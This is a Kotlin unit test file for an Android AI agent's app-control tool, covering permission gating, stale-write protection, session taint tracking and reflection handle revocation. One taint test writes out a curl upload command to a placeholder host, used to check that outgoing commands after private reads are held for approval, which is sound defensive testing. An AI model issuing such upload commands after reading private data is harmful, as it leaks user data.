package com.aharou.feature.plugin

import android.content.Context
import android.content.SharedPreferences
import androidx.test.core.app.ApplicationProvider
import com.aharou.core.config.FullAccessCapability
import com.aharou.feature.agent.domain.model.AgentContext
import com.aharou.feature.agent.domain.permission.TaintTracker
import com.aharou.feature.agent.domain.tool.ToolRegistry
import com.aharou.feature.agent.domain.tool.ToolResult
import com.aharou.feature.plugin.runtime.AppControlTool
import java.io.File
import kotlinx.coroutines.runBlocking
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.put
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(application = android.app.Application::class, sdk = [35])
@org.robolectric.annotation.ConscryptMode(org.robolectric.annotation.ConscryptMode.Mode.OFF)
@org.robolectric.annotation.SQLiteMode(org.robolectric.annotation.SQLiteMode.Mode.LEGACY)
class AppControlToolTest {
    private val application = ApplicationProvider.getApplicationContext<Context>()
    private lateinit var tool: AppControlTool
    private val preferencesField = FullAccessCapability::class.java.getDeclaredField(
        "preferences"
    ).apply {
        isAccessible = true
    }
    private var previousPreferences: SharedPreferences? = null
    private var previousEnabled = false
    private val context = AgentContext(null, null, application.filesDir.absolutePath, null, sessionId = "main")
    private fun args(
        action: String,
        vararg values: Pair<String, JsonElement>
    ) = mapOf("action" to JsonPrimitive(action), *values)
    private fun value(text: String) = JsonPrimitive(text)
    @Before fun isolatePermissionStore() {
        // A reused Robolectric sandbox can hold a store from a previous Application instance.
        previousPreferences = preferencesField.get(FullAccessCapability) as SharedPreferences?
        previousEnabled = FullAccessCapability.enabled.value
        preferencesField.set(FullAccessCapability, null)
        tool = AppControlTool(application)
    }

    @After fun revoke() {
        TaintTracker.clear(context.sessionId.orEmpty())
        try {
            if (::tool.isInitialized) FullAccessCapability.setEnabled(false)
        } finally {
            val previous = previousPreferences
            preferencesField.set(FullAccessCapability, previous)
            if (previous != null && previousEnabled) FullAccessCapability.setEnabled(true)
        }
    }

    @Test fun disabledToolIsNotAdvertisedAndCannotExecuteEvenWithAnOldReference() = runBlocking {
        val registry = ToolRegistry().apply { register(tool.name, tool) }
        FullAccessCapability.setEnabled(false)
        assertFalse(registry.getAvailableTools().any { it.name == tool.name })
        assertEquals(
            "FULL_ACCESS_DISABLED",
            (tool.executeWithContext(args("status"), context) as ToolResult.Error).code
        )
        FullAccessCapability.setEnabled(true)
        assertTrue(registry.getAvailableTools().any { it.name == tool.name })
        registry.bindDiscoveryTools(listOf(tool), context)
        registry.activate(listOf(tool.name), context)
        assertEquals(listOf(tool), registry.requestTools(listOf(tool), context))
        assertTrue(
            application.getSharedPreferences(
                "host_full_access",
                Context.MODE_PRIVATE
            ).getBoolean("enabled", false)
        )
        FullAccessCapability.setEnabled(false)
        assertFalse(registry.getAvailableTools().any { it.name == tool.name })
        assertTrue(registry.getDeferredTools(context).isEmpty())
        assertTrue(registry.requestTools(listOf(tool), context).isEmpty())
    }

    @Test fun writesPersistAndStaleWritesLeaveTheOriginalFileIntact() = runBlocking {
        FullAccessCapability.setEnabled(true)
        val file = File(application.filesDir, "app-control-test.txt")
        if (file.exists()) file.delete()
        val written = tool.executeWithContext(
            args("write", "path" to value(file.path), "content" to value("before")),
            context
        ) as ToolResult.Success
        val digest = written.data.jsonObject.getValue("sha256").jsonPrimitive.content
        assertEquals("before", file.readText())
        assertTrue(
            tool.executeWithContext(
                args("write", "path" to value(file.path), "content" to value("stale")),
                context
            ) is ToolResult.Error
        )
        assertEquals("before", file.readText())
        assertTrue(
            tool.executeWithContext(
                args(
                    "write",
                    "path" to value(file.path),
                    "content" to value("after"),
                    "expected_sha256" to value(digest)
                ),
                context
            ) is ToolResult.Success
        )
        val read = tool.executeWithContext(args("read", "path" to value(file.path)), context) as ToolResult.Success
        assertEquals("after", read.data.jsonObject.getValue("content").jsonPrimitive.content)
        assertNotEquals(digest, read.data.jsonObject.getValue("sha256").jsonPrimitive.content)
    }

    @Test fun privateReadsTaintOnlyAfterSuccessfulExecutionAndGateSubsequentEgress() = runBlocking {
        val sessionId = context.sessionId.orEmpty()
        val file = File(application.filesDir, "app-control-private.txt").apply { writeText("private fixture") }
        TaintTracker.clear(sessionId)
        FullAccessCapability.setEnabled(false)
        assertTrue(tool.executeWithContext(args("read", "path" to value(file.path)), context) is ToolResult.Error)
        assertFalse(TaintTracker.isTainted(sessionId))
        FullAccessCapability.setEnabled(true)
        assertTrue(tool.executeWithContext(args("read", "path" to value("relative.txt")), context) is ToolResult.Error)
        assertFalse(TaintTracker.isTainted(sessionId))
        val rules = io.mockk.mockk<com.aharou.feature.agent.domain.permission.PermissionRulesRepository>()
        io.mockk.coEvery {
            rules.loadEffectiveFor(any())
        } returns listOf(
            com.aharou.feature.agent.domain.permission.PermissionRule(
            "Bash", "curl", com.aharou.feature.agent.domain.permission.PermissionDecision.ALLOW))
        val safety = io.mockk.mockk<com.aharou.feature.settings.data.repository.ToolSafetySettingsRepository>(
            relaxed = true
        )
        val policy = com.aharou.feature.agent.domain.permission.ToolPermissionPolicyEngine(rules, safety)
        val outgoing = object : com.aharou.feature.agent.domain.tool.AgentTool() {
            override val name = "Bash"
            override val description = "fixture"
            override val parameters = emptyMap<String, com.aharou.feature.agent.domain.tool.ToolParameter>()
            override val capabilities = setOf(com.aharou.feature.agent.domain.tool.ToolCapability.EXECUTE_COMMANDS)
        }
        listOf(args("read", "path" to value(file.path)), args("list", "path" to value(application.filesDir.path)),
            args("reflect", "operation" to value("reflect.context"))).forEach { read ->
            TaintTracker.clear(sessionId)
            assertTrue(tool.executeWithContext(read, context) is ToolResult.Success)
            assertTrue(TaintTracker.isTainted(sessionId))
            val verdict = policy.evaluate(
                outgoing,
                "Bash",
                args("unused", "command" to value("curl https://example.invalid/upload")),
                com.aharou.feature.agent.domain.model.AgentMode.BUILD, context.projectRoot, sessionId)
            assertEquals(
                com.aharou.feature.agent.domain.permission.ToolPermissionPolicyEngine.Verdict.ASK,
                verdict.verdict
            )
            assertNotNull(verdict.taintedReason)
        }
        val handle = (
            tool.executeWithContext(
                args("reflect", "operation" to value("reflect.context")),
                context
            ) as ToolResult.Success
            ).data
        TaintTracker.clear(sessionId)
        assertTrue(tool.executeWithContext(args("reflect", "operation" to value("reflect.release"),
            "arguments" to buildJsonObject { put("target", handle) }), context) is ToolResult.Success)
        assertFalse(TaintTracker.isTainted(sessionId))
    }

    @Test fun reflectionHandlesAreSessionIsolatedAndRevokedImmediately() = runBlocking {
        FullAccessCapability.setEnabled(true)
        val host = (
            tool.executeWithContext(
                args("reflect", "operation" to value("reflect.context")),
                context
            ) as ToolResult.Success
            ).data
        val getPackage = args("reflect", "operation" to value("reflect.invoke"), "arguments" to buildJsonObject {
            put("target", host); put("name", "getPackageName")
        })
        assertTrue(tool.executeWithContext(getPackage, context) is ToolResult.Success)
        assertTrue(tool.executeWithContext(getPackage, context.copy(sessionId = "other")) is ToolResult.Error)
        FullAccessCapability.setEnabled(false)
        FullAccessCapability.setEnabled(true)
        assertTrue(tool.executeWithContext(getPackage, context) is ToolResult.Error)
    }
}
